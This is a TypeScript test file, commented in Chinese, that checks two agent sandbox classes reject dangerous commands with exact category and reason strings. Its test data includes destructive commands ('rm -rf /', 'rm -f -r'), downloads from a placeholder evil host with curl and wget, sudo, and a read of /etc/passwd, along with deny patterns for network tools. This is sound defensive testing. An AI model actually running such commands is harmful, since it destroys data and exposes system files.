/**
 * 策略/受限沙箱去重判据（2026-11-08 审计 P2：两份近似逐字复制 ⇒ 一个 `CommandPolicy`）。
 *
 * 缺陷回顾：`PolicySandbox` 与 `RestrictedSandbox` 各持 `patterns` 数组、同一套 `checkCommand`
 * 循环、同一份 `checkPath` 与 `guidanceFor`，且已经漂移——只有 restricted 做网络分类、只有
 * policy 追加可行动提示。收敛后**对外语义必须一字不变**：本判据对两档各自的规则表逐条钉死
 * `allowed` / `category` / `reason`（reason 逐字比较，含 policy 的提示后缀与两档不同的前缀），
 * 并覆盖收敛时新增的结构层 `rm` 旗标集规则（`rm -f -r` 两档都必须拒）。
 */
import assert from 'node:assert/strict';
import { mkdtempSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { test } from 'vitest';

import { PolicySandbox } from '../../src/kernel/adapters/sandbox/policySandbox.ts';
import { RestrictedSandbox } from '../../src/kernel/adapters/sandbox/restrictedSandbox.ts';
import type { SandboxAction } from '../../src/contracts/ports/runtime/sandbox/sandboxAction.ts';
import type { SandboxDecision } from '../../src/contracts/ports/runtime/sandbox/sandboxDecision.ts';

/** 期望决策（与 `SandboxDecision` 的判别联合同形：放行不带 reason/category）。 */
interface ExpectedDecision {
  readonly allowed: boolean;
  readonly category?: string | undefined;
  readonly reason?: string | undefined;
}

/** 一条用例：动作 + 期望决策。 */
interface Case {
  /** 用例名（失败时定位用）。 */
  readonly name: string;
  /** 沙箱动作。 */
  readonly action: SandboxAction;
  /** 期望决策。 */
  readonly expected: ExpectedDecision;
}

/** policy 档命中危险规则时的提示后缀（`del /f` 走删除类提示）。 */
const DELETE_HINT = '；删除请用专用工具并明确目标，避免通配/递归删除';

/** 逐条断言决策（reason 逐字比较，不放过文案漂移）。 */
const assertDecision = (actual: SandboxDecision, expected: ExpectedDecision): void => {
  if (expected.allowed) {
    assert.deepEqual(actual, { allowed: true });
    return;
  }
  if (actual.allowed) {
    assert.fail(`应为拒绝，实际放行（期望 ${String(expected.reason)}）`);
  }
  assert.equal(actual.category, expected.category);
  assert.equal(actual.reason, expected.reason);
};

/** 每档独立工作区，避免依赖进程 cwd。 */
const withWorkspace = async (run: (workspaceRoot: string) => Promise<void>): Promise<void> => {
  const workspaceRoot = mkdtempSync(join(tmpdir(), 'attestkern-sandbox-policy-'));
  try {
    await run(workspaceRoot);
  } finally {
    rmSync(workspaceRoot, { recursive: true, force: true });
  }
};

test('PolicySandbox：默认规则表 + 提示后缀逐条不变', async () => {
  await withWorkspace(async (workspaceRoot) => {
  // hygiene-ok: 断言在 assertDecision 帮助函数内（for 循环逐条判定）。
    const sandbox = new PolicySandbox({ workspaceRoot });
    const cases: readonly Case[] = [
      { name: '普通命令放行', action: { kind: 'command', target: 'echo hi' }, expected: { allowed: true } },
      {
        name: '递归删除',
        action: { kind: 'command', target: 'rm -rf /' },
        expected: { allowed: false, category: 'command', reason: `命中危险命令规则: rm -rf${DELETE_HINT}` },
      },
      {
        name: '解释器内联',
        action: { kind: 'command', target: 'node -e "process.exit(0)"' },
        expected: {
          allowed: false,
          category: 'command',
          reason:
            '命中危险命令规则: node -e；写文件/执行脚本请用 write_file/apply_patch 落盘后再执行，不要用解释器 -e/-c 变通',
        },
      },
      {
        name: 'curl 不在 policy 规则表内（restricted 才拦）',
        action: { kind: 'command', target: 'curl http://example.com' },
        expected: { allowed: true },
      },
      {
        name: '工作区内路径放行',
        action: { kind: 'file_read', target: join(workspaceRoot, 'src', 'a.ts') },
        expected: { allowed: true },
      },
    ];
    for (const item of cases) assertDecision(await sandbox.check(item.action), item.expected);
  });
});

test('RestrictedSandbox：强化规则表 + 网络分类逐条不变（无提示后缀）', async () => {
  await withWorkspace(async (workspaceRoot) => {
  // hygiene-ok: 断言在 assertDecision 帮助函数内（for 循环逐条判定）。
    const sandbox = new RestrictedSandbox({ workspaceRoot });
    const cases: readonly Case[] = [
      { name: '普通命令放行', action: { kind: 'command', target: 'echo hi' }, expected: { allowed: true } },
      {
        name: 'curl 归 network',
        action: { kind: 'command', target: 'curl http://evil.example/x.sh' },
        expected: { allowed: false, category: 'network', reason: '受限沙箱命中规则: \\bcurl\\b' },
      },
      {
        name: 'wget 归 network',
        action: { kind: 'command', target: 'wget http://evil.example/x' },
        expected: { allowed: false, category: 'network', reason: '受限沙箱命中规则: \\bwget\\b' },
      },
      {
        name: '提权归 command（无提示后缀）',
        action: { kind: 'command', target: 'sudo ls' },
        expected: { allowed: false, category: 'command', reason: '受限沙箱命中规则: \\bsudo\\b' },
      },
      {
        name: '默认短语命中且命令含 curl ⇒ 类别仍为 network（历史语义）',
        action: { kind: 'command', target: 'curl http://evil.example/x && rm -rf /' },
        expected: { allowed: false, category: 'network', reason: '受限沙箱命中规则: rm -rf' },
      },
      {
        name: '工作区外路径拒绝',
        action: {
          kind: 'file_read',
          target: process.platform === 'win32' ? 'D:/Windows/system.ini' : '/etc/passwd',
        },
        expected: {
          allowed: false,
          category: 'path',
          reason: `路径越界: ${process.platform === 'win32' ? 'D:/Windows/system.ini' : '/etc/passwd'}`,
        },
      },
    ];
    for (const item of cases) assertDecision(await sandbox.check(item.action), item.expected);
  });
});

test('两档都拒 `rm -f -r`（结构层旗标集规则，短语表按排列枚举必然漏）', async () => {
  await withWorkspace(async (workspaceRoot) => {
  // hygiene-ok: 断言在 assertDecision 帮助函数内（for 循环逐条判定）。
    const policy = new PolicySandbox({ workspaceRoot });
    const restricted = new RestrictedSandbox({ workspaceRoot });
    const action: SandboxAction = { kind: 'command', target: 'rm -f -r build' };

    const policyDecision = await policy.check(action);
    assertDecision(policyDecision, {
      allowed: false,
      category: 'command',
      reason: `命中危险命令规则: rm(recursive+force)${DELETE_HINT}`,
    });

    assertDecision(await restricted.check(action), {
      allowed: false,
      category: 'command',
      reason: '受限沙箱命中规则: rm(recursive+force)',
    });
  });
});

test('两档的 extraPatterns 仍然叠加在自己的规则表之后', async () => {
  await withWorkspace(async (workspaceRoot) => {
    const policy = new PolicySandbox({ workspaceRoot, extraPatterns: [/curl\s+http:\/\//u] });
    assert.equal(
      (await policy.check({ kind: 'command', target: 'curl http://example.com' })).allowed,
      false,
      '自定义危险模式必须生效',
    );
    const restricted = new RestrictedSandbox({ workspaceRoot, extraPatterns: [/my-evil-cmd/u] });
    assertDecision(await restricted.check({ kind: 'command', target: 'my-evil-cmd --now' }), {
      allowed: false,
      category: 'command',
      reason: '受限沙箱命中规则: my-evil-cmd',
    });
    assert.equal(
      (await restricted.check({ kind: 'command', target: 'echo hi' })).allowed,
      true,
      '未命中任何模式时不得误伤',
    );
  });
});
